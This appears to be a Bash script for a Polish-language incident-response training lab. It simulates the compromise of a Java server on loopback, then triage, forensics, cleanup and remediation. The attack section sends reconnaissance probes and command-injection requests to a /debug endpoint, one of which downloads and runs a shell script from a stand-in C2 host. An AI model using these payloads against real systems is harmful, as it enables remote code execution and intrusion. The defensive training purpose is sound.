#!/bin/bash
# Lab 19/08 (Boss): przejęty serwer Linux z aplikacją Java — atak, triage, analiza, detekcje, oczyszczenie.
# Kontener debian:12 (hostname srv-app01). Atakujący 127.0.0.66, C2 127.0.0.77:8000, użytkownicy 127.0.0.10-14.
# Wyjście: KLUCZ<TAB>base64.
set -u
export DEBIAN_FRONTEND=noninteractive
out() { printf '%s\t%s\n' "$1" "$(printf '%s' "$2" | base64 -w0)"; }
apt-get update -qq >/dev/null 2>&1
apt-get install -y -qq openjdk-17-jdk-headless python3 curl procps iproute2 tcpdump >/dev/null 2>&1
mkdir -p /w /lab_c2 /opt/app /var/log/app /nsm && cd /w
for f in App.java c2.py s.sh collector.py triage.sh analyze.py; do sed 's/\r$//' /lab/$f > /w/$f; done
cp /w/s.sh /lab_c2/s.sh
cp /w/App.java /opt/app/
printf 'spring.datasource.url=jdbc:postgresql://db:5432/orders\nspring.datasource.password=Pr0d-DB-2026!\n' > /opt/app/application.properties
JAVA=/usr/lib/jvm/java-17-openjdk-amd64/bin/java
wait_up() { for i in $(seq 1 180); do curl -s http://127.0.0.1:8080/ >/dev/null 2>&1 && return 0; sleep 0.5; done; return 1; }

# ---------- infrastruktura: kolektor (SIEM), NSM, C2 atakującego ----------
python3 /w/collector.py & COLP=$!
tcpdump -i lo -U -w /nsm/c2.pcap 'tcp port 8000' >/dev/null 2>&1 & TCPD=$!
python3 /w/c2.py & C2P=$!
# ---------- baza FIM sprzed incydentu ----------
find /etc /opt/app /root/.ssh /usr/local -xdev -type f 2>/dev/null | sort | xargs -d '\n' sha256sum > /root/fim_base.sha256 2>/dev/null
# ---------- aplikacja (błąd konfiguracji: działa jako root) ----------
$JAVA -XX:-UsePerfData /opt/app/App.java > /tmp/app.log 2>&1 & APPP=$!
wait_up
# ---------- zwykły ruch ----------
for i in $(seq 1 40); do
  ip=127.0.0.$((10 + i % 5)); curl -s --interface $ip http://127.0.0.1:8080/api/orders >/dev/null
  [ $((i % 7)) -eq 0 ] && curl -s --interface $ip http://127.0.0.1:8080/ >/dev/null
done
sleep 2
# ---------- atak ----------
A="curl -s --interface 127.0.0.66"
for p in /actuator/health /actuator/env /.env /admin /api/v1/users /swagger-ui.html; do $A "http://127.0.0.1:8080$p" >/dev/null; done
sleep 1
$A "http://127.0.0.1:8080/debug?cmd=id" >/dev/null
$A "http://127.0.0.1:8080/debug?cmd=uname%20-a%3B%20cat%20/etc/passwd%20%7C%20head%20-3" >/dev/null
sleep 1
$A "http://127.0.0.1:8080/debug?cmd=curl%20-s%20http://127.0.0.77:8000/s.sh%20-o%20/dev/shm/.s%3B%20bash%20/dev/shm/.s" >/dev/null
sleep 4
# zwykły ruch trwa dalej
for i in $(seq 1 10); do curl -s --interface 127.0.0.1$((i % 5)) http://127.0.0.1:8080/api/orders >/dev/null; done
sleep 2
kill $TCPD; sleep 1

# ---------- triage (analityk) ----------
EV=/evidence/srv-app01-$(date -u +%Y%m%dT%H%M%SZ)
BUNDLE_SHA=$(bash /w/triage.sh "$EV" /root/fim_base.sha256)
out BUNDLE "$BUNDLE_SHA $(basename $EV).tgz"
out ANALYSIS "$(python3 /w/analyze.py "$EV")"
out C2_TRUTH "$(cat /c2/requests.log)"
out PS_MASQ "$(ps -eo pid,user,args | grep -E 'kworker|\.kw' | grep -v grep)"
out MANIFEST_HEAD "$(head -5 $EV/manifest.sha256)"

# ---------- ograniczenie i oczyszczenie ----------
for p in /proc/[0-9]*; do [ "$(readlink $p/exe 2>/dev/null)" = "/var/tmp/.kw" ] && kill -9 ${p#/proc/}; done
rm -f /etc/cron.d/php-sessionclean /var/tmp/.kw /dev/shm/.s
sed -i '/root@kali/d' /root/.ssh/authorized_keys; [ -s /root/.ssh/authorized_keys ] || rm -f /root/.ssh/authorized_keys
sed -i 's/Pr0d-DB-2026!/rotated-'"$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')"'/' /opt/app/application.properties  # rotacja sekretu (nowe hasło bazy)
kill $APPP; wait $APPP 2>/dev/null
$JAVA -XX:-UsePerfData -Dfixed=true /opt/app/App.java > /tmp/app2.log 2>&1 & APPP=$!   # wersja z usuniętym /debug
wait_up
out FIXED_DEBUG "$(curl -s -o /dev/null -w '%{http_code}' --interface 127.0.0.66 'http://127.0.0.1:8080/debug?cmd=id')"
out FIXED_ORDERS "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8080/api/orders)"
EV2=/evidence/srv-app01-after
bash /w/triage.sh "$EV2" /root/fim_base.sha256 >/dev/null
out ANALYSIS_AFTER "$(python3 /w/analyze.py "$EV2")"
kill $APPP $C2P $COLP 2>/dev/null
echo DONE
